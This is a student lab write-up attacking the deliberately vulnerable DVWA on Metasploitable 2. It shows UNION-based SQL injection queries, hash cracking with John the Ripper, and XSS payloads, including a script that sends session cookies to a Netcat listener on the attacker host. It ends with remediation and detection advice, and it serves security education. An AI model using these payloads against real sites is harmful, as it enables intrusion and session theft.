# Lab 04: Web Application Attacks (SQL Injection & XSS)

**Category:** Web Application Security / OWASP Top 10 · **Difficulty:** Beginner-Intermediate · **Date:** February–April 2024

## 1. Objective
Identify, exploit, and remediate common web application vulnerabilities—specifically SQL Injection (SQLi) and Cross-Site Scripting (XSS)—against Damn Vulnerable Web Application (DVWA) hosted on Metasploitable 2, and demonstrate post-exploitation credential recovery using John the Ripper alongside automated testing with `sqlmap`.

## 2. Environment

- Attacker: Kali Linux [2024.2]
- Target: DVWA v1.0.7 (on Metasploitable 2: http://198.168.100.4/dvwa/)

- Hypervisor: Oracle VirtualBox
- Network: Isolated NAT lab network (`198.168.100.0/24`)
- Tools: Firefox, Burp Suite, `sqlmap` (1.7.2), John the Ripper, Netcat (`nc`)

## 3. Background
- **SQL Injection (SQLi):** Occurs when untrusted user input is concatenated directly into a backend database query without parameterization or escaping, allowing an attacker to alter query logic, enumerate database schemas, and extract sensitive records via `UNION`-based payloads.
- **Cross-Site Scripting (XSS):** Occurs when an application reflects or stores unvalidated user input inside HTML responses, enabling arbitrary JavaScript execution in a victim's browser:
  - **Reflected XSS:** Payload is delivered via a single request/response cycle (such as a URL query parameter).
  - **Stored XSS:** Payload is saved persistently on the server (such as a guestbook or comment table) and served to subsequent visitors.

## 4. Methodology

### 4.1 SQL Injection on DVWA (Manual & UNION-Based Enumeration)
Configured DVWA security level to `low` (`198.168.100.4/dvwa`) and inspected the backend PHP query (`SELECT first_name, last_name FROM users WHERE user_id = '$id'`).
![source](screenshots/01-inspect.png)
1. **Error-Based Probing:** Entered a single quote (`'`) in the `User ID` input field, triggering a MySQL syntax error that confirmed unsanitized string interpolation.
![err](screenshots/02-err.png)

2. **Authentication / Filter Bypass:** Submitted `' or '1'='1` (and `' % or '0'='0`) to force a truthy `WHERE` clause and dump all first and last names from the `users` table.
![attac](screenshots/03-filter-bypass.png)

3. **Database Fingerprinting via `UNION SELECT`:**
   ```sql
   ' UNION SELECT NULL, VERSION() #
   ' UNION SELECT NULL, database() #
   ```
![uni](screenshots/04-union.png)

Identified MySQL version `5.0.51a-3ubuntu5` and active database `dvwa`.

### 4.2 Schema & Credential Extraction
Queried information_schema.tables and information_schema.columns (`where table_name = 'users'`) to map columns (`user_id, first_name, last_name, user, password, avatar`), then extracted usernames and MD5 password hashes:
```sql
   ' UNION SELECT NULL, table_name FROM information_schema.tables WHERE table_name LIKE 'user%' #
   ' UNION SELECT NULL, concat(table_name,0x0a,column_name) FROM information_schema.columns WHERE table_name = 'users' #
   ' UNION SELECT user, password FROM users #
   ```
![union](screenshots/05-union-null.png)
![union2](screenshots/06-union-null2.png)
![union3](screenshots/07-union-null3.png)

Recovered MD5 hashes for five accounts (`admin, gordonb, 1337, pablo, smithy`). Also reviewed the medium security source code (`mysql_real_escape_string($id`) with unquoted `integer $id`).


### 4.2 Offline Hash Cracking & Automated Testing (John the Ripper & sqlmap)
Saved the extracted username:hash pairs to pass.txt on Kali and cracked the raw MD5 hashes using John the Ripper:
```bash
john pass.txt --format=RAW-MD5
```
![john](screenshots/08-jtr.png)

Recovered plaintext credentials: `admin:password`, `smithy:password`, `gordonb:abc123`, `pablo:letmein`, and `1337:charley.`

### 4.3 Reflected and Stored Cross-Site Scripting (XSS)
Tested both Reflected and Stored XSS modules on DVWA (and permitted test applications) across low and medium security configurations

- Reflected XSS (low): Injected script and HTML event payloads into the name parameter to execute JavaScript in the browser context:
```HTML
"><script>alert(document.cookie)</script>
<b onmouseover=alert('Wufff!')>click me!</b>
<button popovertarget=x>Click me</button><xss ontoggle=alert(1) popover id=x>XSS</xs>
```
![ref](screenshots/09-cookie.png)
![refl](screenshots/10-wuff.png)
![refle](screenshots/11-click.png)

- Stored XSS (low & medium): Inspected the Stored XSS PHP source (str_replace('<script>', '', $name) on medium) and bypassed naive tag stripping using nested tags and alternative HTML5 event handlers (popover / ontoggle):
```HTML
<sc<script>ript>alert(document.cookie)</script>
```
![store](screenshots/12-stored.png)

- Session Cookie Exfiltration Proof of Concept: Started a Netcat listener (nc -lvp 4444) on Kali (198.168.100.5) and injected an image-beacon payload into the DVWA guestbook to capture PHPSESSID (33221eb7b1200ad05b774ae4a2ec597e):
```HTML
<script>new Image().src="[http://198.168.100.5:4444/hacked.php?output=](http://198.168.100.5:4444/hacked.php?output=)"+document.cookie;</script>
```
![cookie](screenshots/13-cookie.png)
![cookie2](screenshots/14-stolen.png)
![cookie3](screenshots/15-actual.png)

## 5. Findings
| Finding | Target | Risk | Evidence |
|---|---|---|---|
| UNION-based SQL Injection in id parameter | DVWA (`/vulnerabilities/sqli/`) | Critical | Screenshots 04–07 |
| Unsalted MD5 password storage with weak passwords | DVWA `users` table | High | Screenshots 05-07 |
| Reflected Cross-Site Scripting (XSS) | DVWA (`/vulnerabilities/xss_r/`) | High | Screenshots 09–11 |
| Stored Cross-Site Scripting & weak `<script>` blacklist | DVWA (`/vulnerabilities/xss_s/`) | High | Screenshots 12 |
| Session cookie (`PHPSESSID`) accessible via `document.cookie` (missing `HttpOnly`) | DVWA (198.168.100.4) | High | Screenshots 13-15 |

## 6. Mitigation / Detection
- **SQL Injection**: Replace string-concatenated SQL queries with parameterized queries (prepared statements via PDO or `mysqli`), enforce strict server-side type validation, and suppress verbose database error messages in production.
- **Credential Storage**: Migrate from unsalted MD5 to salted adaptive password hashing (`bcrypt`, `Argon2id`, or `PBKDF2`) and enforce strong password policies.
- **Cross-Site Scripting & Session Protection**: Apply context-aware output encoding (`htmlspecialchars()` with `ENT_QUOTES` and `UTF-8`), enforce a strict Content Security Policy (CSP), and set `HttpOnly`, `Secure`, and `SameSite` flags on session cookies.
- **Detection**: Alert on SQL syntax keywords (`UNION SELECT, information_schema, ' OR 1=1`) and HTML/JS event attributes (`<script>, onerror, ontoggle, document.cookie`) in WAF and web server access logs.

## 7. Challenges & What I Learned
- In medium security mode, mysql_real_escape_string() escapes quotes, but numeric parameters not enclosed in quotes remain injectable without single quotes—showing why prepared statements are essential.
- Blacklist sanitization like str_replace('<script>', '', $input) is easily bypassed via nested tags (<sc<script>ript>) or non-<script> event handlers.
- Automated tools like sqlmap require valid authenticated session cookies (--cookie) when scanning behind login portals; otherwise, HTTP 302 redirects mask the underlying vulnerability.

## 8. References
-OWASP SQL Injection Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
-OWASP Cross-Site Scripting (XSS) Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
-sqlmap Documentation: https://sqlmap.org/
-John the Ripper Documentation: https://www.openwall.com/john/doc/
-DVWA Project: https://github.com/digininja/DVWA

---
*Performed in an isolated lab for educational purposes only. Targets are intentionally vulnerable machines I own.*



